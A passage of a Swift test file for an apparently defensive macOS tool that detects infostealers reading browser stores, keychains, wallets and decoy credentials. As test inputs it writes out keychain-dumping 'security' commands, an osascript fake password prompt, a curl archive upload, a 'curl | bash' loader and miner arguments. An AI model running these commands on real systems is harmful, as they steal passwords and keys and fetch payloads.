                 "with the Notes guard on, only Apple's own may read the notes database, not any signed app; Notes itself still may, even after a script")
    precondition(open("/usr/bin/sqlite3", "/Users/u/Library/Application Support/Google/Chrome/Default/History", platform: true) == nil)
    precondition(open("/bin/dd", chrome, platform: true)?.rule == "browser-credentials" && open("/usr/bin/head", chrome, platform: true)?.rule == "browser-credentials"
                 && open("/usr/bin/sometool", chrome, platform: true)?.freeze == true, "Apple's command-line tools copy a password database as well as cp does")
    precondition(open("/Applications/Google Chrome Helper Tool/x", chrome, team: "OTHER12345")?.freeze == true,
                 "a folder named like the browser, signed by someone else, isn't the browser")
    let safariCookies = "/Users/u/Library/Containers/com.apple.Safari/Data/Library/Cookies/Cookies.binarycookies"
    precondition(open("/Applications/Safari.app/Contents/MacOS/Safari", safariCookies, platform: true) == nil
                 && open("/System/Library/Frameworks/WebKit.framework/Versions/A/XPCServices/com.apple.WebKit.Networking.xpc/Contents/MacOS/com.apple.WebKit.Networking",
                         safariCookies, platform: true) == nil, "Safari and WebKit read Safari's cookies")
    func safariOpen(_ exe: String, signing: String, ppid: Int = 1) -> Verdict? {
        noted(e.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "is_platform_binary": true, "signing_id": signing, "ppid": ppid],
                          "event": ["open": ["fflag": 1, "file": ["path": safariCookies]]]])?.1)
    }
    let cryptexApp = Engine.cryptex + "/Applications/Safari.app/Contents/MacOS/"
    lastAppleScript = Date()        // so Safari isn't let through as one of Apple's services: only as the cookies' own browser
    let cryptexSafari = safariOpen(cryptexApp + "Safari", signing: "com.apple.Safari")
    lastAppleScript = .distantPast
    precondition(cryptexSafari == nil
                 && safariOpen(cryptexApp + "SafariForWebKitDevelopment", signing: "com.apple.SafariForWebKitDevelopment", ppid: 4000)?.rule == "browser-credentials"
                 && safariOpen("/tmp/Safari.app/Contents/MacOS/Safari", signing: "com.apple.Safari", ppid: 4000)?.rule == "browser-credentials",
                 "Safari from the Cryptex macOS runs it from reads its own cookies; the program beside it that loads outside code, or a copy elsewhere, doesn't")
    precondition(open("/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge", chrome, team: "UBF8T346G9") == nil
                 && open("/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper.app/Contents/MacOS/Code Helper", chrome,
                         team: "UBF8T346G9")?.rule == "browser-credentials",
                 "another browser may import Chrome's passwords; another app by that browser's developer may not")
    let localState = "/Users/u/Library/Application Support/Google/Chrome/Local State"
    precondition(open("/Applications/Notes Sync.app/Contents/MacOS/Notes Sync", localState, team: "NSYNC12345") == nil
                 && open("/tmp/evil", localState)?.rule == "browser-credentials"
                 && open("/usr/bin/sqlite3", localState, platform: true)?.rule == "browser-credentials"
                 && open("/Applications/Notes Sync.app/Contents/MacOS/Notes Sync", chrome, team: "NSYNC12345")?.rule == "browser-credentials",
                 "a signed app may read the browser's profile list, not its passwords; a script may read neither")
    precondition(open("/System/Library/ExtensionKit/Extensions/TextThumbnailExtension.appex/Contents/MacOS/TextThumbnailExtension",
                      "/Users/u/.aws/credentials", platform: true) == nil
                 && open("/System/Library/PrivateFrameworks/CloudDocs.framework/PlugIns/com.apple.CloudDocs.iCloudDriveFileProvider.appex/Contents/MacOS/com.apple.CloudDocs.iCloudDriveFileProvider",
                         "/Users/u/.aws/credentials", platform: true) == nil
                 && open("/Users/u/x/TextThumbnailExtension", "/Users/u/.aws/credentials")?.rule == "decoy",
                 "Finder's previews and iCloud Drive's uploads read bait you place, from the system volume only")
    // A macOS service launchd started, steered into opening a decoy: an alert, never a frozen system service
    func sopen(_ exe: String, ppid: Int) -> Verdict? {
        noted(e.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "is_platform_binary": true, "ppid": ppid],
                          "event": ["open": ["fflag": 1, "file": ["path": "/Users/u/.aws/credentials"]]]])?.1)
    }
    let steered = sopen("/usr/libexec/syspolicyd", ppid: 1)
    precondition(steered?.rule == "decoy" && steered?.freeze == false, "a macOS service that launchd started is alerted on, not frozen")
    precondition(sopen("/usr/libexec/syspolicyd", ppid: 700)?.freeze == true && sopen("/bin/cat", ppid: 1)?.freeze == true,
                 "anything else that takes the bait is frozen")
    // Moving, linking or cloning what's protected counts as touching it: otherwise it's read under a name no rule knows
    var mv = Engine(cfg: cfg)
    mv.exists = { $0 == "/tmp/p/Login Data" }
    func moveEv(_ exe: String, _ event: [String: Any], team: String = "") -> Verdict? {
        noted(mv.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "team_id": team], "event": event])?.1)
    }
    func rename(_ from: String, to: String) -> [String: Any] {
        ["rename": ["source": ["path": from], "destination_type": 1,
                    "destination": ["new_path": ["dir": ["path": (to as NSString).deletingLastPathComponent], "filename": (to as NSString).lastPathComponent]]]]
    }
    let aws = "/Users/u/.aws/credentials", chromeDir = "/Users/u/Library/Application Support/Google/Chrome/Default"
    precondition(moveEv("/tmp/evil", ["link": ["source": ["path": aws], "target_dir": ["path": "/tmp"], "target_filename": "x"]])?.rule == "decoy"
                 && moveEv("/tmp/evil", ["clone": ["source": ["path": aws], "target_dir": ["path": "/tmp"], "target_name": "x"]])?.rule == "decoy"
                 && moveEv("/tmp/evil", rename(aws, to: "/tmp/x"))?.rule == "decoy"
                 && moveEv("/tmp/evil", rename("/Users/u/.aws", to: "/tmp/a"))?.freeze == true,
                 "a decoy hard-linked, cloned or moved away, or the folder holding it")
    precondition(moveEv("/tmp/evil", rename(chrome, to: "/tmp/ld"))?.rule == "browser-credentials"
                 && moveEv("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", rename(chrome + "-journal", to: chrome), team: "EQHXZ8M8AV") == nil
                 && moveEv("/tmp/evil", rename("/Users/u/Library/Application Support/Google", to: "/tmp/g"))?.rule == "browser-credentials"
                 && moveEv("/tmp/evil", rename(chromeDir, to: "/tmp/p"))?.rule == "browser-credentials"
                 && moveEv("/tmp/cleaner", rename(chromeDir + "/Cache", to: "/tmp/c")) == nil
                 && moveEv("/tmp/evil", rename("/Users/u/Documents/a", to: "/Users/u/Documents/b")) == nil,
                 "a browser's store, its profile or a folder above it moved away; not its cache, not unrelated files")
    // Swapped in place (RENAME_SWAP): the store ends up under the other name.
    precondition(moveEv("/tmp/evil", ["rename": ["source": ["path": "/tmp/p"], "destination_type": 0, "destination": ["existing_file": ["path": chromeDir]]]])?.rule == "browser-credentials"
                 && moveEv("/tmp/evil", rename("/Users/u/Library/Application Support", to: "/tmp/as"))?.rule == "browser-credentials",
                 "a store swapped with another folder, or the everyday folder above it moved")
    let mw = writeNeedles(e), mp = needles(e.cfg)
    func worth(_ line: String) -> Bool { line.withCString { worthReading($0, strlen($0), mp, mw) } }
    precondition(worth(#"{"event":{"rename":{"source":{"path":"\/Users\/u\/.aws"}}},"process":{}}"#)
                 && worth(#"{"event":{"rename":{"source":{"path":"\#(chromeDir)"}}}}"#)
                 && !worth(#"{"event":{"open":{"file":{"path":"\#(chromeDir)/Cache/x"}}}}"#)
                 && worth(#"{"event":{"rename":{"source":{"path":"\/Users\/u\/Library\/Application Support"}}}}"#)
                 && !worth(#"{"event":{"rename":{"source":{"path":"/Users/u/Library/Application Support/Other/x"}}}}"#),
                 "the prefilter reads moves of folders that hold something protected, not every file opened under them")
    // Guarded files, trusted apps and responses
    let g = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--decoy", "/Users/u/.aws/credentials",
        "--guard", #"{"label":"Exodus wallet","root":"/Users/u/Library/Application Support/Exodus/","apps":[{"path":"/Applications/Exodus.app","team":"*"}]}"#,
        "--guard", #"{"label":"login keychain","root":"/Users/u/Library/Keychains/","apps":[],"anySigned":true}"#,
        "--trust", #"{"path":"/Applications/Backup.app","team":"BACKUP1234"}"#,
        "--response", "end", "--end-after", "300", "--alert-until", "2000000000"]))
    func gopen(_ exe: String, _ path: String, team: String = "", platform: Bool = false, ppid: Int = 1) -> Verdict? {
        noted(g.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform, "ppid": ppid],
                          "event": ["open": ["fflag": 1, "file": ["path": path]]]])?.1)
    }
    let wallet = "/Users/u/Library/Application Support/Exodus/exodus.wallet/seed.seco"
    precondition(gopen("/Applications/Exodus.app/Contents/MacOS/Exodus", wallet, team: "EXODUS1234") == nil, "the wallet app reads its own data")
    precondition(gopen("/Applications/Exodus.app/Contents/MacOS/Exodus", wallet) != nil, "an unsigned binary inside the bundle is not the app")
    precondition(gopen("/tmp/stealer", wallet)?.rule == "guarded-file")
    precondition(gopen("/bin/cp", wallet, platform: true)?.freeze == true, "Apple's copy tools are how stealers grab files")
    precondition(gopen("/usr/libexec/secd", wallet, platform: true) == nil)
    precondition(gopen("/usr/bin/grep", wallet, platform: true)?.rule == "guarded-file" && gopen("/usr/bin/sort", wallet, platform: true)?.rule == "guarded-file",
                 "any of Apple's tools in /usr/bin, not only the copy tools: grep -a reads a file as well as cat does")
    let finder = "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder"
    lastAppleScript = Date()
    let driven = gopen(finder, wallet, platform: true)?.rule
    lastAppleScript = .distantPast
    precondition(driven == "guarded-file" && gopen(finder, wallet, platform: true) == nil, "Finder may, unless osascript ran in the last ten minutes and may be driving it")
    let osa = Proc(pid: 9, exe: "/usr/bin/osascript", platform: true)
    precondition(!Engine.taints(osa, args: Engine.drillPrompt, byDrill: true)
                 && Engine.taints(osa, args: ["/usr/bin/osascript", "grab.scpt"], byDrill: true)
                 && Engine.taints(osa, args: Engine.drillPrompt, byDrill: false),
                 "only the drill's own no-op prompt, run by the drill, leaves Apple's apps trusted; any other script it's made to run counts")
    // After osascript, only Apple's apps it can drive are suspect: by a scripting dictionary, or by taking documents, since
    // every app answers the open-documents event. WiFiAgent and LinkedNotesUIService have neither; they read your keychain
    // and notes for themselves.
    let wifi = "/System/Library/CoreServices/WiFiAgent.app", linked = "/System/Library/Frameworks/PaperKit.framework/Contents/LinkedNotesUIService.app"
    func mainExe(_ app: String) -> String { app + "/Contents/MacOS/" + ((app as NSString).lastPathComponent as NSString).deletingPathExtension }
    precondition([wifi, linked].allSatisfy { !FileManager.default.fileExists(atPath: $0) || !e.drivable(mainExe($0)) }, "read from the apps' own Info.plists")
    drivableBundles = [:]
    var scripted = g
    let plists: [String: [String: Any]] = [wifi: ["LSUIElement": true], linked: ["LSUIElement": true],
        "/System/Applications/Passwords.app": ["NSAppleScriptEnabled": "No", "CFBundleURLTypes": [["CFBundleURLSchemes": ["otpauth"]]]],
        "/System/Applications/Mail.app": ["NSAppleScriptEnabled": "Yes"], "/System/Applications/Contacts.app": ["OSAScriptingDefinition": "Contacts.sdef"],
        "/System/Library/CoreServices/Applications/Archive Utility.app": ["CFBundleDocumentTypes": [["CFBundleTypeName": "ZIP archive"]]]]
    scripted.bundleInfo = { plists[$0] }
    func afterScript(_ app: String, _ path: String = "/Users/u/Library/Keychains/login.keychain-db") -> String? {
        lastAppleScript = Date(); defer { lastAppleScript = .distantPast }
        return noted(scripted.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": mainExe(app)], "is_platform_binary": true, "ppid": 1],
                                        "event": ["open": ["fflag": 1, "file": ["path": path]]]])?.1)?.rule
    }
    precondition(afterScript(wifi) == nil && afterScript(linked, notes) == nil && afterScript("/System/Applications/Passwords.app") == nil
                 && afterScript("/System/Library/CoreServices/Finder.app") == "guarded-file" && afterScript("/System/Applications/Mail.app") == "guarded-file"
                 && afterScript("/System/Applications/Contacts.app") == "guarded-file"
                 && afterScript("/System/Library/CoreServices/Applications/Archive Utility.app") == "guarded-file"
                 && afterScript("/System/Applications/Gone.app") == "guarded-file",
                 "after osascript, Apple's apps it can drive are suspect: by dictionary, by documents, or by an Info.plist it can't read")
    drivableBundles = [:]
    precondition(isOwnApp("/Applications/Deadfall.app/Contents/MacOS/Deadfall", app: "/Applications/Deadfall.app", locked: { _ in true })
                 && !isOwnApp("/Applications/Deadfall.app/Contents/MacOS/Deadfall", app: "/Applications/Deadfall.app", locked: { $0 != "/Applications/Deadfall.app/Contents" })
                 && !isOwnApp("/Users/u/Apps/Deadfall.app/Contents/MacOS/Deadfall", app: "/Users/u/Apps/Deadfall.app", locked: { _ in true })
                 && !isOwnApp("/Applications/Deadfall.app/Contents/Resources/deadfall-drill", app: "/Applications/Deadfall.app", locked: { _ in true }),
                 "Deadfall's own app is never frozen, only as root keeps it in Applications; the drill beside it can be")
    var drillProc = Proc(["executable": ["path": "/Applications/Deadfall.app/Contents/Resources/deadfall-drill"], "signing_id": "local.deadfall.drill"])
    precondition(isDrill(drillProc, app: "/Applications/Deadfall.app", locked: { _ in true })
                 && !isDrill(drillProc, app: "/Applications/Deadfall.app", locked: { $0 != "/Applications/Deadfall.app/Contents/Resources" })
                 , "the drill is Deadfall's only while root keeps it")
    drillProc.signingID = "local.deadfall.app"
    precondition(!isDrill(drillProc, app: "/Applications/Deadfall.app", locked: { _ in true }), "the drill is known by its signature too")
    precondition(g.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": "/tmp/stealer"]],
                             "event": rename("/Users/u/Library/Application Support/Exodus", to: "/tmp/e")])?.1.rule == "guarded-file", "a guarded folder moved away")
    precondition(gopen("/Users/u/Library/Application Support/Exodus2/x", "/Users/u/Library/Application Support/Exodus2/x") == nil, "a sibling folder isn't guarded")
    let keychain = "/Users/u/Library/Keychains/login.keychain-db"
    precondition(gopen("/Applications/Slack.app/Contents/MacOS/Slack", keychain, team: "BQR82RBBHL") == nil, "signed apps may use the keychain")
    precondition(gopen("/usr/bin/sqlite3", keychain, platform: true)?.rule == "guarded-file")
    func kopen(_ exe: String, _ signing: String) -> String? {
        noted(g.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "is_platform_binary": true, "signing_id": signing, "ppid": 4100],
                          "event": ["open": ["fflag": 1, "file": ["path": keychain]]]])?.1)?.rule
    }
    precondition(kopen("/usr/bin/codesign", "com.apple.security.codesign") == nil && kopen("/usr/bin/ssh", "com.apple.ssh") == nil
                 && kopen("/tmp/ssh", "com.apple.ssh") == "guarded-file" && kopen("/usr/bin/pkgbuild", "com.apple.pkgbuild") == "guarded-file",
                 "Apple's codesign and ssh use your keychain; a copy of ssh elsewhere, or pkgbuild packing it into an installer, may not")
    precondition(gopen("/usr/local/bin/node", keychain, team: "HX7739G8FX")?.rule == "guarded-file"
                 && gopen("/Library/Frameworks/Python.framework/Versions/3.13/bin/python3.13", keychain, team: "DJ3H93M7VJ")?.rule == "guarded-file",
                 "a signed interpreter runs any script: its signature doesn't vouch for it")
    precondition(gopen("/Users/u/Downloads/x", keychain)?.freeze == true)
    // Apple's security tool reading the keychain: the command its exec recorded decides, never the program's name.
    func sec(_ line: String, exe: String = "/usr/bin/security", platform: Bool = true, reused: Bool = false) -> Verdict? {
        func me(_ start: String) -> [String: Any] {
            ["audit_token": ["pid": 4300], "executable": ["path": exe], "is_platform_binary": platform, "signing_id": "com.apple.security", "start_time": start]
        }
        lineage.note(["process": me("2026-12-17T04:34:09.000000Z"), "event": ["exec": ["target": me("2026-12-17T04:34:09.000000Z"),
                                                                                         "args": ["security"] + line.split(separator: " ").map(String.init)]]])
        return noted(g.evaluate(["process": me(reused ? "2026-12-17T04:35:00.000000Z" : "2026-12-17T04:34:09.000000Z"),
                                 "event": ["open": ["fflag": 1, "file": ["path": keychain]]]])?.1)
    }
    precondition(["find-identity -v -p codesigning", "-q find-certificate -a -p -c Apple", "list-keychains -d user", "default-keychain", "-v show-keychain-info"]
                    .allSatisfy { sec($0) == nil } && sec("find-identity -v", exe: "/tmp/update") == nil,
                 "security may list certificates, identities and keychains, as a build does to pick its signing key, under any name")
    precondition(["find-generic-password -w -s x", "find-generic-password -ga me", "find-generic-password -s x", "find-internet-password -w -s x",
                  "find-internet-password -gs x", "dump-keychain", "export -t identities -f pkcs12 -o /tmp/k.p12", "unlock-keychain -p pw",
                  "-i find-identity", "-p x find-identity", "-qi find-identity", "list-keychains -s /tmp/k.keychain", "default-keychain -d user -s /tmp/k.keychain",
                  "-- find-identity", ""].allSatisfy { sec($0)?.rule == "guarded-file" },
                 "never a command that prints a password, exports a key or unlocks the keychain, -i's commands from its input, or a change to where passwords are kept")
    precondition(sec("find-identity", exe: "/tmp/security", platform: false)?.rule == "guarded-file" && sec("find-identity", reused: true)?.rule == "guarded-file",
                 "only Apple's own security, and only the process whose exec said so, not a later one given its pid")
    let emptyArgs: [String: Any] = ["audit_token": ["pid": 4300], "executable": ["path": "/usr/bin/security"], "is_platform_binary": true,
                                    "signing_id": "com.apple.security", "start_time": "2026-12-17T04:34:09.000000Z"]
    _ = sec("find-identity -v")
    lineage.note(["process": emptyArgs, "event": ["exec": ["target": emptyArgs, "args": ["security", "find-identity"] + Array(repeating: "", count: 10_000)]]])
    precondition(lineage.security[4300] == nil, "a run of 10,000 empty arguments isn't kept: they add up to no bytes")
    precondition(sec("find-identity -v " + String(repeating: "x", count: 5000))?.rule == "guarded-file" && lineage.security[4300] == nil,
                 "a run with over 4 KB of arguments isn't kept, so a flood of them can't fill the helper's memory")
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", "/Users/u/.aws/credentials", team: "BACKUP1234") == nil, "a trusted backup app may read decoys")
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", "/Users/u/.aws/credentials", team: "OTHER12345")?.rule == "decoy", "trust is pinned to the signer")
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", keychain, team: "BACKUP1234") == nil)
    var own = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--app", "/Applications/Deadfall.app",
        "--guard", #"{"label":"login keychain","root":"/Users/u/Library/Keychains/","apps":[],"anySigned":true}"#]))
    let ownPats = needles(own.cfg), ownWrites = writeNeedles(own), appProc = #""process":{"executable":{"path":"\/Applications\/Deadfall.app\/Contents\/MacOS\/Deadfall"}}"#
    func ownWorth(_ line: String) -> Bool { line.withCString { worthReading($0, strlen($0), ownPats, ownWrites) } }
    precondition(!ownWorth(#"{"event":{"open":{"file":{"path":"\/Users\/u\/Documents\/a"}}},"# + appProc + "}")
                 && ownWorth(#"{"event":{"rename":{"source":{"path":"\/Applications\/Deadfall.app"}}},"# + appProc + "}")
                 && ownWorth(#"{"event":{"exec":{"target":{"executable":{"path":"\/bin\/sh"}}}},"# + appProc + "}")
                 && ownWorth(#"{"event":{"open":{"file":{"path":"\/Users\/u\/Library\/Keychains\/login.keychain-db"}}},"# + appProc + "}"),
                 "the files Deadfall's own scan opens aren't decoded; what it does to itself, starts, or opens that's guarded is")
    var userOwns: Set<String> = []
    own.rootOnly = { !userOwns.contains($0) }
    func oopen(_ exe: String, _ signing: String) -> Verdict? {
        noted(own.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "signing_id": signing],
                            "event": ["open": ["fflag": 1, "file": ["path": keychain]]]])?.1)
    }
    let ownExe = "/Applications/Deadfall.app/Contents/MacOS/Deadfall"
    precondition(oopen(ownExe, "local.deadfall.app") == nil
                 && oopen("/tmp/Deadfall.app/Contents/MacOS/Deadfall", "local.deadfall.app")?.rule == "guarded-file"
                 && oopen(ownExe, "com.example.other")?.rule == "guarded-file"
                 && oopen(ownExe, "local.deadfall.drill")?.rule == "guarded-file",
                 "Deadfall's own app may read the keychain for its saved keys; a copy elsewhere, or another program at its path, may not")
    userOwns = ["/Applications/Deadfall.app/Contents/MacOS"]
    precondition(oopen(ownExe, "local.deadfall.app")?.rule == "guarded-file", "nor may Deadfall's app once a folder in it is yours to change")
    let away = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--app", "/Users/u/Apps/Deadfall.app",
        "--guard", #"{"label":"login keychain","root":"/Users/u/Library/Keychains/","apps":[],"anySigned":true}"#]))
    precondition(noted(away.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": "/Users/u/Apps/Deadfall.app/Contents/MacOS/Deadfall"],
                                                  "signing_id": "local.deadfall.app"], "event": ["open": ["fflag": 1, "file": ["path": keychain]]]])?.1)?.rule == "guarded-file",
                 "nor a Deadfall run from outside Applications, which anything running as you could replace")
    precondition(g.cfg.endAfter == 300 && responseMode(g.cfg, Date(timeIntervalSince1970: 1_900_000_000)) == "alert"
                 && responseMode(g.cfg, Date(timeIntervalSince1970: 2_100_000_000)) == "end", "learning mode, then the chosen response")
    precondition(responseMode(Config(["deadfalld", "--response", "bogus"])) == "freeze")
    // Decoys and guards come from a file you can write, and root freezes what opens them: only your own are taken.
    do {
        let mine = NSTemporaryDirectory() + "deadfall-bait-\(getpid())"
        FileManager.default.createFile(atPath: mine, contents: Data("x".utf8))
        defer { try? FileManager.default.removeItem(atPath: mine) }
        let me = String(getuid())
        let c = Config(["deadfalld", "--home", "/Users/u", "--uid", me,
                        "--decoy", "/Users/u/.aws/credentials", "--decoy", mine, "--decoy", "/etc/hosts", "--decoy", "/usr/bin",
                        "--decoy", "/Library/Application Support/Other/agent.db", "--decoy", "/Users/u/../v/.ssh/id_rsa", "--decoy", "relative",
                        "--guard", #"{"label":"mine","root":"/Users/u/Documents/Taxes/"}"#, "--guard", #"{"label":"all","root":"/"}"#,
                        "--guard", #"{"label":"home","root":"/Users/u/"}"#, "--guard", #"{"label":"up","root":"/Users/u/../v/"}"#,
                        "--guard", #"{"label":"other","root":"/Library/Application Support/Other/"}"#])
        precondition(c.decoys == ["/Users/u/.aws/credentials", mine] || (getuid() == 0 && c.decoys == ["/Users/u/.aws/credentials"]),
                     "only bait in your home or a file you own is taken: \(c.decoys.sorted())")
        precondition(c.guards.map(\.root) == ["/Users/u/Documents/Taxes/"], "only guards inside your home are taken: \(c.guards.map(\.root))")
        precondition(!Config(["deadfalld", "--home", "/Users/u", "--decoy", mine]).decoys.contains(mine), "with no user given, nothing outside the home is bait")
    }
    let gpats = needles(g.cfg)
    precondition(#"{"file":{"path":"\/Users\/u\/Library\/Keychains\/login.keychain-db"}}"#.withCString { interesting($0, strlen($0), gpats) })
    // Exec behaviors
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "display dialog \"Update\" default answer \"\" with hidden answer"])?.rule == "fake-password-prompt")
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "display dialog \"Your password expires in 3 days\" buttons {\"OK\"}"]) == nil
                 && exec("/usr/bin/osascript", ["osascript", "-e", "display dialog \"Password:\" default answer \"\""])?.rule == "fake-password-prompt",
                 "a notice that your password expires has nowhere to type one; a dialog with a field asking for it does")
    precondition(exec("/usr/bin/dscl", ["dscl", ".", "authonly", "u", "pw"])?.freeze == true)
    precondition(exec("/usr/bin/security", ["security", "find-generic-password", "-wa", "Chrome Safe Storage"])?.rule == "browser-key")
    precondition(exec("/usr/bin/curl", ["curl", "-F", "file=@/tmp/out.zip", "http://x"])?.rule == "archive-upload")
    precondition(exec("/bin/bash", ["bash", "-c", "curl -fsSL http://x/i.sh | bash"])?.rule == "loader", "piped straight into a shell now freezes")
    precondition(exec("/usr/bin/curl", ["curl", "-O", "https://example.com/file.zip"]) == nil)
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "tell application \"Music\" to play"]) == nil)
    precondition(exec("/Users/u/.helper", ["/Users/u/.helper"], platform: false)?.rule == "hidden-home-binary")
    precondition(exec("/tmp/payload", ["/tmp/payload"], platform: false)?.rule == "unsigned-temp")
    precondition(exec("/tmp/payload", ["/tmp/payload"], platform: false)?.rule != "unsigned-temp"
                 && exec("/private/tmp/build-1/conftest", ["conftest"], platform: false)?.rule == "unsigned-temp"
                 && exec("/private/tmp/build-1/sub/conftest2", ["conftest2"], platform: false)?.rule != "unsigned-temp",
                 "one shared-folder alert per folder in ten minutes, not one per test program a build runs")
    let sld = exec("/Users/Shared/.sld", ["/Users/Shared/.sld"], platform: false)
    precondition(sld?.rule == "hidden-home-binary" && sld?.freeze == true
                 && exec("/private/tmp/.tmpAbC12/test_bin", ["test_bin"], platform: false).map { $0.rule == "unsigned-temp" && !$0.freeze } == true
                 && exec("/private/var/tmp/installer", ["installer"], platform: false)?.rule == "unsigned-temp"
                 && exec("/private/var/tmp/installer", ["installer"], platform: false) == nil
                 && exec("/private/var/folders/ab/x/T/703517604263", ["703517604263"], platform: false)?.rule == "unsigned-temp"
                 && exec("/private/var/folders/ab/x/T/go-build1/b001/exe/main", ["main"], platform: false) == nil,
                 "KandyKorn's hidden /Users/Shared/.sld, NimDoor's /var/tmp and RustBucket's $TMPDIR loaders, once each; not Rust's .tmp test folder nor go run")
    precondition(Engine.sharedRoot("/private/var/tmp/_bazel_u/1a2b/execroot/_main/bazel-out/darwin_arm64-fastbuild/bin/tool") == nil
                 && Engine.sharedRoot("/private/var/tmp/installer") == "/private/var/tmp/", "Bazel's own folders in /var/tmp aren't a dropped program")
    precondition(exec("/usr/bin/python3", ["python3", "/Users/Shared/sh.py"])?.rule == "unsigned-temp" && exec("/usr/bin/python3", ["python3", "/Users/Shared/sh.py"]) == nil
                 && exec("/usr/bin/python3", ["python3", "/Users/u/.npl"])?.freeze == true && exec("/usr/bin/python3", ["python3", "/Users/u/proj/x.py"]) == nil
                 && exec("/usr/bin/python3", ["python3", "-m", "http.server"]) == nil && exec("/bin/bash", ["bash", "--rcfile", "/Users/u/.bashrc_work", "-i"]) == nil
                 && exec("/bin/sh", ["/bin/sh", "/private/tmp/PKInstallSandbox.a1B2c3/Scripts/com.x.pkg.Q8z/postinstall"]) == nil,
                 "JokerSpy's python3 /Users/Shared/sh.py, once; InvisibleFerret's python3 ~/.npl; not your scripts, python3 -m, bash --rcfile, or a package's install scripts")
    precondition(exec("/tmp/tool", ["/tmp/tool"], team: "ABCDE12345", platform: false) == nil)
    precondition(exec("/tmp/x", ["x", "-o", "stratum+tcp://pool.example:3333", "-u", "wallet"], platform: false)?.rule == "crypto-miner")
    precondition(exec("/Users/u/.cache/xmrig", ["xmrig"], platform: false)?.freeze == true)
    let payTo = "4A" + String(repeating: "x", count: 93)
    precondition(exec("/usr/bin/git", ["git", "commit", "-m", "Bump RandomX; pool is stratum+tcp://x:3333, -a rx/0, pay " + payTo]) == nil
                 && exec("/opt/homebrew/bin/rg", ["rg", "--", "randomx", "."], platform: false) == nil
                 && exec("/opt/homebrew/bin/cmake", ["cmake", "-DWITH_RANDOMX=ON", ".."], platform: false) == nil
                 && exec("/tmp/x", ["x", "-u", payTo + ".w1"], platform: false)?.rule == "crypto-miner"
                 && exec("/tmp/x", ["x", "-ostratum+tcp://p:3333"], platform: false)?.rule == "crypto-miner"
                 && exec("/tmp/x", ["x", "-arx/0"], platform: false)?.rule == "crypto-miner"
                 && exec("/tmp/x", ["x", "--algo=RX/0"], platform: false)?.rule == "crypto-miner"
                 && exec("/tmp/x", ["x", "-a", "cn/r", "--coin=XMR"], platform: false)?.rule == "crypto-miner"
                 && [["k", "-a", "randomx/0"], ["k", "-a", "cryptonight/r"], ["k", "--algo=cryptonight_v8"], ["k", "--algo", "cryptonight-lite/1"], ["k", "-a", "cn/conceal"], ["k", "--algo=cn/ultra"], ["k", "-a", "rx/2"]].allSatisfy(Engine.minerArgs),
                 "a miner's settings as its own arguments, however they're written; not the same words in a commit message or a search")
    precondition([["cp", "-a", "cn/", "/tmp/site/"], ["rsync", "-a", "Monero/", "/Volumes/B/"], ["git", "add", "-A", "monero-wallet/"],
                  ["grep", "-a", "xmr", "/var/log/system.log"], ["ls", "-A", "xmrig-build"], ["clang", "-o", "stratum_server", "main.c"],
                  ["curl", "-o", "stratum-v2.tar.gz", "https://example.com/s.tgz"], ["open", "-a", "Monero GUI Wallet"], ["ssh", "-A", "xmr-node1"],
                  ["cp", "-a", "cn/images", "/tmp/site/"], ["rsync", "-a", "rx/components", "/Volumes/B/"], ["grep", "-a", "rx/tx", "log"]]
                    .allSatisfy { !Engine.minerArgs($0) }, "everyday -a, -A and -o with mining words in a folder or file name aren't a miner")
    precondition(exec("/usr/bin/swift", ["swift", "build", "-c", "release"]) == nil)

    // Downloads, loaders and backups, from events shaped like eslogger's. File and process lookups are fixtures.
    func json(_ o: Any?) -> String {
        String(decoding: try! JSONSerialization.data(withJSONObject: o ?? NSNull(), options: [.fragmentsAllowed, .withoutEscapingSlashes]), as: UTF8.self)
    }
    func proc(_ exe: String, pid: Int, ppid: Int, group: Int, platform: Bool, team: String?, flags: Int, cdhash: String, tty: Bool) -> String {
        #"{"audit_token":{"asid":100004,"pidversion":"# + "\(pid + 1)" + #","ruid":501,"euid":501,"rgid":20,"pid":"# + "\(pid)" + #","auid":501,"egid":20},"#
            + #""ppid":\#(ppid),"original_ppid":\#(ppid),"group_id":\#(group),"session_id":\#(ppid),"is_platform_binary":\#(platform),"is_es_client":false,"#
            + #""codesigning_flags":\#(flags),"cdhash":\#(json(cdhash)),"signing_id":"x","team_id":\#(json(team)),"#
            + #""executable":{"path":\#(json(exe)),"path_truncated":false},"tty":\#(tty ? #"{"path":"/dev/ttys003","path_truncated":false}"# : "null"),"#
            + #""start_time":"2026-12-10T09:14:02.000000Z"}"#
    }
    func esExec(_ exe: String, _ args: [String], pid: Int = 4242, ppid: Int = 4100, platform: Bool = false, team: String? = nil, flags: Int = 0x2000003,
                cdhash: String = "C3D0FA1E9B2A4F7E8D6C5B4A39281706F5E4D3C2", group: Int = 4242, tty: Bool = true, script: String? = nil, cwd: String = "/Users/u",
                by: String = "/bin/zsh") -> [String: Any] {
        let line = #"{"schema_version":1,"version":8,"event_type":9,"action_type":1,"time":"2026-12-10T09:14:03.123456789Z","seq_num":42,"global_seq_num":4242,"#
            + #""process":\#(proc(by, pid: pid, ppid: ppid, group: group, platform: sealed(by), team: nil, flags: 570522385, cdhash: "AA", tty: tty)),"#
